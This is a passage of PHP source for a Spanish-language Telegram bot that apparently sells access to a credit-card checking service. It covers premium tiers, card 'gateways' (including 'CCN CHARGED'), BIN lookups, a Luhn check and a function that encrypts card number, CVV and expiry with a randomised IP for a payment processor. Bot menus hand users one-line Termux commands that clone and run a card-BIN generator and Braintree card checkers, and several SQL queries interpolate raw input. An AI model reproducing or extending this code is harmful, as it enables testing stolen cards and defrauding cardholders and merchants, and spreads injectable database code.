            if ($hours > 0) $timeText .= "{$hours}h ";
            if ($minutes > 0) $timeText .= "{$minutes}m";
            
            $expireDate = date('d/m/Y H:i', $expireTime);
            $premiumExpires = "║  ⏳ Expira: {$expireDate}\n║  ⌛ Tiempo: " . trim($timeText);
            $premiumStatus = '🟢 Active';
        } else {
            $expiredDate = date('d/m/Y H:i', $expireTime);
            $premiumExpires = "║  ❌ Expiró: {$expiredDate}";
            $premiumStatus = '🔴 Expired';
        }
    }
    
    $rankText = $role;
    $rankEmoji = '👤';
    if ($role == 'Premium' || $role == 'Admin' || $role == 'Owner') {
        $rankEmoji = '👑';
    }
    if (!empty($apodo) && $role == 'Premium') {
        $rankText = $apodo;
    }
    
    $queryUsername = $userInfo['username'] ?? '@unknown';
    $queryName = $userInfo['name'] ?? 'Usuario';

    $keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '⚡ Gateway', 'callback_data' => 'tpgate'],
                ['text' => '🛠️ Tools', 'callback_data' => 'tool']
            ],
            [
                ['text' => '◀️ Volver', 'callback_data' => 'return']
            ]
        ]
    ];

$freecommands = urlencode("<b>
╔══════════════════════════════╗
║      👺 𝐔𝐒𝐄𝐑 𝐏𝐑𝐎𝐅𝐈𝐋𝐄 👺      
╠══════════════════════════════╣
║  🆔 User ID: <code>$queryUserId</code>
║  👤 Username: $queryUsername
║  📛 Nombre: $queryName
╠══════════════════════════════╣
║  $rankEmoji Rango: <code>$rankText</code>
║  📊 Estado: $premiumStatus
$premiumExpires
╚══════════════════════════════╝</b>");
$free = json_encode($keyboard);
        $hasPhoto = isset($query["message"]["photo"]) || isset($query["message"]["caption"]);
        if ($hasPhoto) {
            file_get_contents("$website/editMessageCaption?chat_id=$cchatid2&caption=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        } else {
            file_get_contents("$website/editMessageText?chat_id=$cchatid2&text=$freecommands&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$free");
        }
}

if ($cdata2 == "es"){ 
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "ACESSO DENEGADO";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userId_escaped = pg_escape_string($roles, $queryUserId);
$idioma_escaped = pg_escape_string($roles, $CALL_TEXT_DATA);
@pg_query($roles, "UPDATE prmiumtime SET idioma='$idioma_escaped' WHERE userid='$userId_escaped'");
$text = "Your language preference has been updated to: " . $CALL_TEXT_DATA;
answerCallbackQuery($queryId, $text, true);
}


if ($cdata2 == "en"){ 
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "ACESSO DENEGADO";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userId_escaped = pg_escape_string($roles, $queryUserId);
$idioma_escaped = pg_escape_string($roles, $CALL_TEXT_DATA);
@pg_query($roles, "UPDATE prmiumtime SET idioma='$idioma_escaped' WHERE userid='$userId_escaped'");
$text = "Your language preference has been updated to: " . $CALL_TEXT_DATA;
answerCallbackQuery($queryId, $text, true);
}


if ($cdata2 == "ru"){ 
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "ACESSO DENEGADO";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userId_escaped = pg_escape_string($roles, $queryUserId);
$idioma_escaped = pg_escape_string($roles, $CALL_TEXT_DATA);
@pg_query($roles, "UPDATE prmiumtime SET idioma='$idioma_escaped' WHERE userid='$userId_escaped'");
$text = "Your language preference has been updated to: " . $CALL_TEXT_DATA;
answerCallbackQuery($queryId, $text, true);
}

if ($cdata2 == "pt"){ 
    if ($queryOriginId !== null && $queryOriginId != $queryUserId) {
        $response = "ACESSO DENEGADO";
        answerCallbackQuery($queryId, $response, true);
        exit;
}
$userId_escaped = pg_escape_string($roles, $queryUserId);
$idioma_escaped = pg_escape_string($roles, $CALL_TEXT_DATA);
@pg_query($roles, "UPDATE prmiumtime SET idioma='$idioma_escaped' WHERE userid='$userId_escaped'");
$text = "Your language preference has been updated to: " . $CALL_TEXT_DATA;
answerCallbackQuery($queryId, $text, true);
}

// ============ TERMUX CONSOLE CALLBACKS ============
if ($cdata2 == "termux_login"){ 
    $loginMsg = "
<b>🔐 AUTENTICACION REQUERIDA</b>

<code>╔══════════════════════════════════════╗
║  Envia tu password para acceder      ║
║  al panel de vendedor                ║
╠══════════════════════════════════════╣
║                                      ║
║  Comando: /termux_auth [password]    ║
║                                      ║
║  Ejemplo:                            ║
║  /termux_auth MiClave123             ║
║                                      ║
╚══════════════════════════════════════╝</code>";
    
    bot('sendMessage', [
        'chat_id' => $cchatid2,
        'parse_mode' => 'HTML',
        'text' => $loginMsg
    ]);
    answerCallbackQuery($queryId, "Ingresa tu password", false);
}

if ($cdata2 == "termux_info"){ 
    $infoMsg = "
<b>🖥️ TERMUX CONSOLE PRO v3.0</b>

<code>╔══════════════════════════════════════╗
║  INFORMACION DEL SISTEMA             ║
╠══════════════════════════════════════╣
║                                      ║
║  • Version: 3.0 PRO                  ║
║  • Sistema de acceso por password    ║
║  • Panel de vendedor incluido        ║
║  • Comandos exclusivos               ║
║  • Consola web interactiva           ║
║  • Scripts de instalacion            ║
║                                      ║
╠══════════════════════════════════════╣
║  STATUS: ONLINE                      ║
║  SECURITY: MAXIMUM                   ║
╚══════════════════════════════════════╝</code>";
    
    bot('sendMessage', [
        'chat_id' => $cchatid2,
        'parse_mode' => 'HTML',
        'text' => $infoMsg
    ]);
    answerCallbackQuery($queryId, "Info del sistema", false);
}

if ($cdata2 == "termux_panel" || $cdata2 == "termux_tools" || $cdata2 == "termux_stats" || $cdata2 == "termux_balance" || $cdata2 == "termux_config" || $cdata2 == "termux_logs"){ 
    $text = "Autenticate primero con /termux_auth [password]";
    answerCallbackQuery($queryId, $text, true);
}

if ($cdata2 == "termux_logout"){ 
    $logoutMsg = "
<code>╔══════════════════════════════════════╗
║  ❌ SESION CERRADA                   ║
╠══════════════════════════════════════╣
║                                      ║
║  Hasta pronto!                       ║
║                                      ║
║  Usa /termux para iniciar            ║
║  nuevamente                          ║
║                                      ║
╚══════════════════════════════════════╝</code>";
    
    bot('sendMessage', [
        'chat_id' => $cchatid2,
        'parse_mode' => 'HTML',
        'text' => $logoutMsg
    ]);
    answerCallbackQuery($queryId, "Sesion cerrada", false);
}

if ($cdata2 == "termux_open_console"){
    answerCallbackQuery($queryId, "Abriendo consola web...", false);
}

if ($cdata2 == "termux_op1"){ 
    $opcion1 = "
<b>🔥 BinsGenRH - Generador de Bins</b>

<code>╔══════════════════════════════════════════╗
║  🖥️ INSTALACION AUTOMATICA              ║
╠══════════════════════════════════════════╣
║  [████████████████████] 100%             ║
╚══════════════════════════════════════════╝</code>

<b>⚡ INSTALACION AUTOMATICA (1 CLICK):</b>
<i>Copia y pega esta linea en Termux:</i>

<code>pkg update -y && pkg upgrade -y && pkg install git python toilet -y && git clone https://github.com/RealHackRH593/BinsGenRH && cd BinsGenRH && bash requirement.sh && chmod +x * && python3 mundobins.py</code>

<b>━━━━━━━━━━━━━━━━━━━━━━━━━━━</b>

<b>📋 O PASO A PASO:</b>
<code>pkg update -y && pkg upgrade -y
pkg install git python toilet -y
git clone https://github.com/RealHackRH593/BinsGenRH
cd BinsGenRH
bash requirement.sh
chmod +x *
python3 mundobins.py</code>

<b>━━━━━━━━━━━━━━━━━━━━━━━━━━━</b>

<b>🔑 CREDENCIALES:</b>
<code>Usuario: nowen
Password: XNeEugavFGzzzTtS3zzd25jcxA==</code>";

    bot('sendMessage', [
        'chat_id' => $cchatid2,
        'parse_mode' => 'HTML',
        'text' => $opcion1
    ]);
    answerCallbackQuery($queryId, "🔥 BinsGenRH listo!", false);
}

if ($cdata2 == "termux_op2"){ 
    $opcion2 = "
<b>⚡ BraintreeCHK - Checker Braintree</b>

<code>╔══════════════════════════════════════════╗
║  🖥️ INSTALACION AUTOMATICA              ║
╠══════════════════════════════════════════╣
║  [████████████████████] 100%             ║
╚══════════════════════════════════════════╝</code>

<b>⚡ INSTALACION AUTOMATICA (1 CLICK):</b>
<i>Copia y pega esta linea en Termux:</i>

<code>termux-setup-storage && pkg update -y && pkg upgrade -y && pkg install python git -y && pip install --upgrade pip && git clone https://github.com/KianSantang777/BraintreeCHK.git && cd BraintreeCHK && chmod +x run.sh && ./run.sh</code>

<b>━━━━━━━━━━━━━━━━━━━━━━━━━━━</b>

<b>📋 O PASO A PASO:</b>
<code>termux-setup-storage
pkg update -y && pkg upgrade -y
pkg install python git -y
pip install --upgrade pip
git clone https://github.com/KianSantang777/BraintreeCHK.git
cd BraintreeCHK
chmod +x run.sh
./run.sh</code>";

    bot('sendMessage', [
        'chat_id' => $cchatid2,
        'parse_mode' => 'HTML',
        'text' => $opcion2
    ]);
    answerCallbackQuery($queryId, "⚡ BraintreeCHK listo!", false);
}

if ($cdata2 == "termux_op3"){ 
    $opcion3 = "
<b>💎 BraintreeCHK Pro - Version Profesional</b>

<code>╔══════════════════════════════════════════╗
║  🖥️ INSTALACION AUTOMATICA PRO          ║
╠══════════════════════════════════════════╣
║  [████████████████████] 100%             ║
╚══════════════════════════════════════════╝</code>

<b>⚡ INSTALACION AUTOMATICA (1 CLICK):</b>
<i>Copia y pega esta linea en Termux:</i>

<code>termux-setup-storage && pkg update -y && pkg upgrade -y && pkg install python git nano -y && pip install --upgrade pip requests colorama && git clone https://github.com/KianSantang777/BraintreeCHK.git && cd BraintreeCHK && chmod +x run.sh && ./run.sh</code>

<b>━━━━━━━━━━━━━━━━━━━━━━━━━━━</b>

<b>📋 O PASO A PASO:</b>
<code>termux-setup-storage
pkg update -y && pkg upgrade -y
pkg install python git nano -y
pip install --upgrade pip requests colorama
git clone https://github.com/KianSantang777/BraintreeCHK.git
cd BraintreeCHK
chmod +x run.sh
./run.sh</code>

<b>💎 Version PRO con dependencias adicionales</b>";

    bot('sendMessage', [
        'chat_id' => $cchatid2,
        'parse_mode' => 'HTML',
        'text' => $opcion3
    ]);
    answerCallbackQuery($queryId, "💎 BraintreeCHK Pro listo!", false);
}
// ============ FIN TERMUX CALLBACKS ============

function Luhn($cc)
    {
        $number=preg_replace('/\D/', '',$cc);
        $number_length=strlen($number);
        $parity=$number_length % 2;
        $total=0;
  
    for ($i=0; $i<$number_length; $i++) {
            $digit=$number[$i];
        if ($i % 2 == $parity) {
             $digit*=2;
        if ($digit > 9) {
            $digit-=9;
        }
}
            $total+=$digit;
     }

     return ($total % 10 == 0) ? '' : "ERROR";
}
       

function add_days($timestamp,$days){
    $future = $timestamp + (60*60*24*str_replace('d','',$days));
    return $future;
}

function add_hours($timestamp, $hours) {
    $future = $timestamp + (60 * 60 * str_replace('h', '', $hours));
    return $future;
}

function add_minutes($timestamp,$minutes){
    $future = $timestamp + (60*str_replace('m','',$minutes));
    return $future;
}

function Zoura_Encr($Data, $fieldKey)
{
    $i = explode("|", $Data);
    $cc = $i[0];
    $mes = $i[1];
    $ano = $i[2];
    $cvv = $i[3];

    $ipRan = rand(100, 999).'.'.rand(100, 999).'.'.rand(100, 999).'.'.rand(100, 999);
    $fieldToEncrypt = "#$ipRan#$cc#$cvv#$mes#$ano";
    $formattedPublicKey = "-----BEGIN PUBLIC KEY-----\n$fieldKey\n-----END PUBLIC KEY-----";

    $base64EncodedData = base64_encode($fieldToEncrypt);

    $publicKey = openssl_get_publickey($formattedPublicKey);

    openssl_public_encrypt($base64EncodedData, $encryptedData, $publicKey);

    $base64EncryptedData = base64_encode($encryptedData);

    openssl_free_key($publicKey);

    return $base64EncryptedData;
}

#Funcion de verificación 

function razon2($Gaterr){
    global $roles;
    $veripremium = "SELECT razon FROM gateroff WHERE Gater='$Gaterr'";
    $res = pg_query($roles, $veripremium);
    if (pg_num_rows($res) != 0) {
        while ($fila = pg_fetch_array($res)) {
            return $fila['razon'];
        }
    }else{
        #logsummary("ERROR");
        return 'Has no comment';
    }
}

function verifiAdmin($userID){
    global $roles, $Mi_Id;
    if (strval($userID) === strval($Mi_Id)) {
        return true;
    }
    $userID = pg_escape_string($roles, strval($userID));
    $res = @pg_query($roles, "SELECT * FROM admin WHERE userid='$userID'");
    if ($res && pg_num_rows($res) != 0) {
        return true;
    } else {
        return false;
    }
}

function FreeUserRegister($str) {
    global $roles;
    $str = pg_escape_string($roles, $str);
    $res = @pg_query($roles, "SELECT COUNT(*) as cnt FROM userpublic WHERE iduser='$str'");
    if ($res) {
        $row = pg_fetch_assoc($res);
        if ($row && $row['cnt'] > 0) {
            return true;
        }
    }
    return false;
}


function verifiPremium($userID) {
    global $roles, $Mi_Id;
    if (strval($userID) === strval($Mi_Id)) {
        return true;
    }
    $userID = pg_escape_string($roles, strval($userID));
    $currentTime = time();
    $res = @pg_query($roles, "SELECT timedate FROM prmiumtime WHERE userid='$userID'");
    if ($res && pg_num_rows($res) > 0) {
        $row = pg_fetch_assoc($res);
        $timedate = isset($row['timedate']) ? (int)$row['timedate'] : 0;
        if ($timedate > 0 && $timedate > $currentTime) {
            return true;
        }
    }
    return false;
}



    function country($bin){ 
        global $roles; 
        $veripremium = "SELECT country FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['country']; 
        } 
    }else{
        #logsummary("ERROR");
        return False;
    }
}
     
    function brannd($bin){ 
        global $roles; 
        $veripremium = "SELECT brand FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['brand']; 
        } 
    }else{
        #logsummary("ERROR");
        return False;
    }
}
    function Emoji($bin){ 
        global $roles; 
        $veripremium = "SELECT Emoji FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['Emoji']; 
        } 
    }else{
        #logsummary("ERROR");
        return False;
    }
}
    function type($bin){ 
        global $roles; 
        $veripremium = "SELECT type FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['type']; 
        } 
    } else{
        #logsummary("ERROR");
        return False;
    }
}
    function level($bin){ 
        global $roles; 
        $veripremium = "SELECT level FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['level']; 
        } 
    }else{
        #logsummary("ERROR");
        return False;
    }
} 




    function bank($bin){ 
        global $roles; 
        $veripremium = "SELECT bank FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['bank']; 
        } 
    }else{
        #logsummary("ERROR");
        return False;
    }
} 
    function binnumber($bin){ 
        global $roles; 
        $veripremium = "SELECT bin FROM bins WHERE bin='$bin'"; 
        $res = pg_query($roles, $veripremium); 
        if (pg_num_rows($res) != 0) { 
            while ($fila = pg_fetch_array($res)) { 
                return $fila['bin']; 
        } 
    }else{
        #logsummary("ERROR");
        return False;
    }
}
function verifiUser($userID){
    global $roles;
    $veripremium = "SELECT * FROM users WHERE iduser='$userID'";
    $res = pg_query($roles, $veripremium);
    
    if ($res) {
        if (pg_num_rows($res) != 0) {
            return true;
        } else {
            return false;
        }
    } else {
        error_log("Error en la consulta: " . pg_last_error($roles));
        return false;
    }
}



function verifniBan($userId){
        global $roles;
        $banus = "SELECT * FROM ban WHERE iduser='$userId'";
        $res = pg_query($roles, $banus);
        if (pg_num_rows($res) != 0) {
            return true;
        }else{
            #logsummary("ERROR");
            return False;
        }
    }

    function cleoosp($string) {
        $str = preg_replace("/[^0-9]/", " ", $string);
           return $str; 
    }
# FUNCION ANTIE
$config['adminID'] = $Mi_Id;
$timespma['anti_spam_timer'] = "60";
$timAsp = infouser($userId);
$Aps = $timAsp['Antispma'] ?? '20';
$timespma['premium'] = $Aps;

function fetchUser($userID){
    global $roles;
    $dataf = pg_query($roles,"SELECT * FROM users WHERE userid='$userID'");

    return ($dataf->num_rows == 1) ? $dataf->fetch_assoc() : false;
}


function existsLastCheckedpremium($userID){
    $conn = getDbConnection();
    if (!$conn) return false;
    
    $userID_escaped = pg_escape_string($conn, $userID);
    $dataf = @pg_query($conn, "SELECT * FROM antispampremiun WHERE userid='$userID_escaped'");

    if(!$dataf || pg_num_rows($dataf) == 0){
        return false;
    }

    $userData = pg_fetch_assoc($dataf);
    
    return $userData['last_checked_on'];
}

function pc($userID){
    $conn = getDbConnection();
    if (!$conn) return false;
    
    $userID_escaped = pg_escape_string($conn, $userID);
    $dataf = @pg_query($conn, "SELECT * FROM antispampremiun WHERE userid='$userID_escaped'");

    if(!$dataf || pg_num_rows($dataf) == 0){
        return false;
    }

    $userData = pg_fetch_assoc($dataf);
    
    return $userData['tatus'];
}







function antispamCheckperemium($userID){
    global $config;
    global $timespma;
    
    $conn = getDbConnection();
    if (!$conn) return false;

    $antiSpamGey = existsLastCheckedpremium($userID);
    $tatu = pc($userID);
    if($userID == $config['adminID'] || verifiAdmin($userID)){
        return false;
    }

    $userID_escaped = pg_escape_string($conn, $userID);
    
    if($antiSpamGey === false){
        @pg_query($conn, "INSERT INTO antispampremiun (userid,last_checked_on) VALUES ('$userID_escaped','".time()."')");
        return false;
    }else{
        if(time() - $antiSpamGey > $timespma['premium']){
            @pg_query($conn, "UPDATE antispampremiun set last_checked_on = '".time()."' WHERE userid = '$userID_escaped'");
            return false;
        }else{
            return $timespma['premium'] - (time() - $antiSpamGey);
        }
    }
}
function existsLastChecked($userID){
    $conn = getDbConnection();
    if (!$conn) return false;
    
    $userID_escaped = pg_escape_string($conn, $userID);
    $dataf = @pg_query($conn, "SELECT * FROM antispam WHERE userid='$userID_escaped'");

    if(!$dataf || pg_num_rows($dataf) == 0){
        return false;
    }

    $userData = pg_fetch_assoc($dataf);
    
    return $userData['last_checked_on'];
}



function antispamCheck($userID){
    global $config;
    global $timespma;
    
    $conn = getDbConnection();
    if (!$conn) return false;

    $antiSpamGey = existsLastChecked($userID);
    
    if($userID == $config['adminID'] || verifiAdmin($userID) || verifiPremium($userID) || veritimepremium($userID) || verificadroCrdediuser($userID)){
        return false;
    }
    
    $userID_escaped = pg_escape_string($conn, $userID);
    
    if($antiSpamGey === false){
        @pg_query($conn, "INSERT INTO antispam (userid,last_checked_on) VALUES ('$userID_escaped','".time()."')");
        return false;
    }else{
        if(time() - $antiSpamGey > $timespma['anti_spam_timer']){
            @pg_query($conn, "UPDATE antispam set last_checked_on = '".time()."' WHERE userid = '$userID_escaped'");
            return false;
        }else{
            return $timespma['anti_spam_timer'] - (time() - $antiSpamGey);
        }
    }
}




function fetchAPIKey($userID){
    global $roles;
    $key = pg_query($roles,"SELECT sk_live FROM users WHERE iduser = '$userID'");
    $key = $key->fetch_assoc();
    return $key['sk_live'];

}

function updateAPIKey($userID,$key){
    global $roles;
    $key2 = pg_query($roles,"UPDATE users SET sk_live = '$key' WHERE iduser = $userID");
    if (pg_num_rows($key2) > 0) {
        logsummary ("se guardo el sk");
    }else{
        logsummary("Erro");
    }
}


function bannedbin($bin){
        $bugbin = file_get_contents('banned.txt');
    $exploded = explode("\n", $bugbin);
    if (in_array($bin, $exploded)) {
    return true;
     }
}


$directorios = [
    'Gateway/',
    'Gateway/mass/',
    'Gateway/CCN/',
    'Gateway/CCN CHARGED/',
    'Gateway/Funtcion/',
    'Gateway/Free/',
    'Tool_Admin/',
    'Tool/',
    'Fuwc/'
];

// Recorrer cada directorio
foreach ($directorios as $directorio) {
    // Verificar que el directorio exista y sea realmente un directorio
    if (is_dir($directorio)) {
        // Obtener una lista de todos los archivos en el directorio
        $archivos = scandir($directorio);

        // Iterar sobre los archivos
        foreach ($archivos as $archivo) {
            // Construir la ruta completa del archivo
            $rutaArchivo = $directorio . $archivo;

            // Verificar si el archivo es un archivo PHP y no es un directorio ni . ni ..
            if (is_file($rutaArchivo) && substr($archivo, -4) === '.php') {
                // Incluir el archivo
                include $rutaArchivo;
            }
        }
    }
}


// flush();

// reply_to($chatId,$message_id_1,$keyboard,$keyboard, "<b>Sorry! %0AGive Me Valid City Name %0AEX: <code>!weather Bokaro</code></b>");
if(file_exists(getcwd().('/cookie.txt'))){
unlink('cookie.txt');

}

define('API_KEY',$botToken);



function botSendLocalPhoto($chat_id, $photo_path, $caption, $reply_to = null, $reply_markup = null) {
    $bot_key = getenv('TELEGRAM_BOT_TOKEN') ?: API_KEY;
    $api_url = "https://api.telegram.org/bot$bot_key/sendPhoto";
    
    $post_fields = [
        'chat_id' => $chat_id,
        'photo' => new CURLFile(realpath($photo_path)),
        'caption' => $caption,
        'parse_mode' => 'HTML'
    ];
    
    if ($reply_to) {
        $post_fields['reply_to_message_id'] = $reply_to;
    }
    if ($reply_markup) {
        $post_fields['reply_markup'] = $reply_markup;
    }
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $api_url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    
    $result = curl_exec($ch);
    curl_close($ch);
    
    return json_decode($result, true);
}

function bot($method, $data = []) {
    // Usar el token correcto de la variable de entorno
    $bot_key = getenv('TELEGRAM_BOT_TOKEN') ?: API_KEY;
    $api_url = "https://api.telegram.org/bot$bot_key/$method";

    $client = new Client([
        'timeout'  => 30.0, 
        RequestOptions::SYNCHRONOUS => true,
        'connect_timeout' => 10.0, // Tiempo de espera para conectar en segundos
        'max_redirects' => 3, // Número máximo de redirecciones
        'http_errors' => false, // No lanzar excepciones en códigos de error HTTP
    ]);

    $success = false;
    $result = null;

    while (!$success) {
        try {
            // Enviar solicitud a la API de Telegram
            $response = $client->post($api_url, [
                'headers' => [
                    'Content-Type' => 'application/json',
                ],
                'json' => $data,
            ]);

            // Obtener el cuerpo de la respuesta
            $result = $response->getBody()->getContents();
            $decoded_result = json_decode($result, true);

            if (!empty($decoded_result)) {
                $success = true;
                return $decoded_result;
            } else {
                error_log("Error: Respuesta no válida desde Telegram API");
                usleep(50000); // Esperar 1 segundo antes de reintentar
            }
        } catch (RequestException $e) {
            $error_message = $e->getMessage();

            // Manejar errores específicos
            if ($e->getCode() == 28 || $e->getCode() == 7) { // CURLE_OPERATION_TIMEOUTED y CURLE_COULDNT_CONNECT
                sleep(1); // Esperar 1 segundo antes de reintentar
            } else {
                // Loggear el error
                error_log("Error al enviar solicitud a Telegram: $error_message");
                return false;
            }
        }
    }
    return false;
}








function sendPhoto($chat_id,$text,$photo,$keyboard,$message_id){
    bot('sendPhoto',[
    'chat_id'=>$chat_id,
    'caption'=>$text,
    'photo'=>$photo,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
    'reply_markup'=>$keyboard]);
   }


   function verificadroCrdediuser($userID){
    global $roles;
    $veripremium = "SELECT * FROM creditos WHERE userdid='$userID'";
    $res = pg_query($roles, $veripremium);
    if (pg_num_rows($res) != 0) {
        return true;
    }else{
        #logsummary("ERROR");
        return False;
    }
}

function veritimepremium($userID){
    global $roles;
    if (empty($userID) || !$roles) {
        return false;
    }
    $userID_escaped = pg_escape_string($roles, $userID);
    $veripremium = "SELECT * FROM prmiumtime WHERE userid='$userID_escaped'";
    $res = @pg_query($roles, $veripremium);
    if ($res && pg_num_rows($res) != 0) {
        $row = pg_fetch_assoc($res);
        $timedate = isset($row['timedate']) ? (int)$row['timedate'] : 0;
        if ($timedate > 0 && $timedate > time()) {
            return true;
        }
        return false;
    }
    return false;
}

function getUserRankAndInfo($userId, $telegramUsername = '', $telegramFirstname = '') {
    global $roles, $Mi_Id, $firstname;
    
    $userFirstname = $telegramFirstname ?: $firstname ?: '';
    
    if (empty($userId)) {
        $displayName = formatDisplayUsername($userFirstname, $telegramUsername);
        return ['rank' => 'User', 'username' => $displayName ?: 'User'];
    }
    
    $dbInfo = getDbUserInfo($userId);
    $dbName = isset($dbInfo['name']) ? $dbInfo['name'] : '';
    $dbUsername = isset($dbInfo['username']) ? $dbInfo['username'] : '';
    $finalName = !empty($dbName) ? $dbName : $userFirstname;
    $finalUsername = !empty($dbUsername) ? $dbUsername : $telegramUsername;
    
    if (isOwner($userId)) {
        $displayName = formatDisplayUsername($finalName, $finalUsername);
        return ['rank' => 'Owner', 'username' => $displayName ?: 'Owner'];
    }
    
    if (verifiAdmin($userId)) {
        $displayName = formatDisplayUsername($finalName, $finalUsername);
        return ['rank' => 'Admin', 'username' => $displayName ?: 'Admin'];
    }
    
    if (veritimepremium($userId)) {
        $userInfo = infouser($userId);
        $apodo = isset($userInfo['apodo']) && !empty($userInfo['apodo']) ? $userInfo['apodo'] : 'Premium';
        $displayName = formatDisplayUsername($finalName, $finalUsername);
        return ['rank' => $apodo, 'username' => $displayName ?: 'Premium'];
    }
    
    if (FreeUserRegister($userId)) {
        $displayName = formatDisplayUsername($finalName, $finalUsername);
        return ['rank' => 'Free', 'username' => $displayName ?: 'User'];
    }
    
    $displayName = formatDisplayUsername($userFirstname, $telegramUsername);
    return ['rank' => 'User', 'username' => $displayName ?: 'User'];
}

function formatDisplayUsername($name, $username) {
    $name = trim($name ?? '');
    $username = trim($username ?? '');
    
    if ($username === '@' || $username === '') {
        $username = '';
    } elseif (!empty($username) && substr($username, 0, 1) !== '@') {
        $username = '@' . $username;
    }
    
    if (!empty($name) && !empty($username)) {
        return $name . ' ' . $username;
    } elseif (!empty($name)) {
        return $name;
    } elseif (!empty($username)) {
        return $username;
    }
    return '';
}

function getDbUsername($userId) {
    global $roles;
    if (empty($userId) || !$roles) {
        return '';
    }
    $userId_escaped = pg_escape_string($roles, $userId);
    $sql = "SELECT username, name FROM userpublic WHERE iduser='$userId_escaped' LIMIT 1";
    $result = @pg_query($roles, $sql);
    if ($result && pg_num_rows($result) > 0) {
        $row = pg_fetch_assoc($result);
        return $row['username'] ?? '';
    }
    return '';
}

function getDbUserInfo($userId) {
    global $roles;
    if (empty($userId) || !$roles) {
        return ['username' => '', 'name' => ''];
    }
    $userId_escaped = pg_escape_string($roles, $userId);
    $sql = "SELECT username, name FROM userpublic WHERE iduser='$userId_escaped' LIMIT 1";
    $result = @pg_query($roles, $sql);
    if ($result && pg_num_rows($result) > 0) {
        $row = pg_fetch_assoc($result);
        return [
            'username' => $row['username'] ?? '',
            'name' => $row['name'] ?? ''
        ];
    }
    return ['username' => '', 'name' => ''];
}

function timepremi($bin){ 
    global $roles; 
    $verivum = "SELECT timedate FROM prmiumtime WHERE userid=$bin"; 
    $res = pg_query($roles, $verivum); 
    if (pg_num_rows($res) != 0) { 
        while ($fila = pg_fetch_array($res)) { 
            return $fila['timedate']; 
    } 
}else{
    #logsummary("ERROR");
    return False;
}
}

function sendaction($chatId, $action){
        bot('sendchataction',[
        'chat_id'=>$chatId,
        'action'=>$action
        ]);
        }
    
    
    function calculartimepo($fechaini,$fechafinal){
        $date1 = date_create($fechaini);
        $datat2 = date_create($fechafinal);
        $restan = date_diff($date1,$datat2);
        
       $tiempo = array();
       foreach ($restan as $valor){
       $tiempo[]= $valor;
       }
       return  $tiempo;
       }
       
function deleteprm($id){
    global $roles,$username,$chatId,$r_username,$website,$message_id;
    echo "Procesando...";
    $id_escaped = pg_escape_string($roles, $id);
    $result = @pg_query($roles, "SELECT timedate FROM prmiumtime WHERE userid='$id_escaped' LIMIT 1");
    $count = $result ? pg_num_rows($result) : 0;
    if ($count == 0) {
        echo "Does not exist db";
        return;
    }
    $user = pg_fetch_assoc($result);
    if (time() > $user["timedate"]) {
    $timeElapsed = time() - $user["timedate"];

    $days = floor($timeElapsed / (60 * 60 * 24));
    $hours = floor(($timeElapsed % (60 * 60 * 24)) / (60 * 60));
    $minutes = floor(($timeElapsed % (60 * 60)) / 60);
    $seconds = $timeElapsed % 60;
    
    $resp = "El período de suscripción ha vencido hace $days días, $hours horas, $minutes minutos y $seconds segundos. Se procederá con el baneo temporal de los Grupos";

    bot('sendMessage', [
            'chat_id' => $id,
            'reply_to_message_id'=>$message_id,
            'parse_mode'=>'HTML',
            'text' =>$resp
        ]);
        
        file_get_contents("$website/kickChatMember?chat_id=-1001711130201&user_id=$id");
        @pg_query($roles, "DELETE FROM prmiumtime WHERE userid='$id_escaped'");
        echo 'successfully deleted';
        if ($chatId == "-1001711130201") {
        bot('sendMessage', [
            'chat_id' => -1001711130201,
            'reply_to_message_id'=>$message_id,
            'parse_mode'=>'HTML',
            'text' =>$resp
        ]);
    }
} else {
        echo "El tiempo aún no ha vencido";
    }
}




function segundos_tiempo($segundos) {
    $minutos = $segundos / 60;
    $horas = floor($minutos / 60);
    $minutos2 = $minutos % 60;
    $segundos_2 = $segundos % 60 % 60 % 60;
    if ($minutos2 < 10) 
        $minutos2 = '0'.$minutos2;
    
    if ($segundos_2 < 10) 
        $segundos_2 = '0'.$segundos_2;
    
    if ($segundos < 60) { /* segundos */
        $resultado = round($segundos).' Segundos';
    }
    elseif($segundos > 60 && $segundos < 3600) { /* minutos */
        $resultado = $minutos2
            .':'
            .$segundos_2
            .' Minutos';
    } else { /* horas */
        $resultado = $horas . ':' . $minutos2 . ':' . $segundos_2 . ' Horas';
    }
    return $resultado;
}


function Dcred($userId)
{
    global $roles;

    $Cree = Credis($userId);
    $timess = $Cree['Tiempo'] ?? null;
    if (empty($timess)) {
        return false;
    }
    $userData = $timess - time();
    
    if ($userData <= 0) {
        $userId_escaped = pg_escape_string($roles, $userId);
        $res = @pg_query($roles, "DELETE FROM creditos WHERE userdid = '$userId_escaped'");
        if ($res) {
            return true;
        } else {
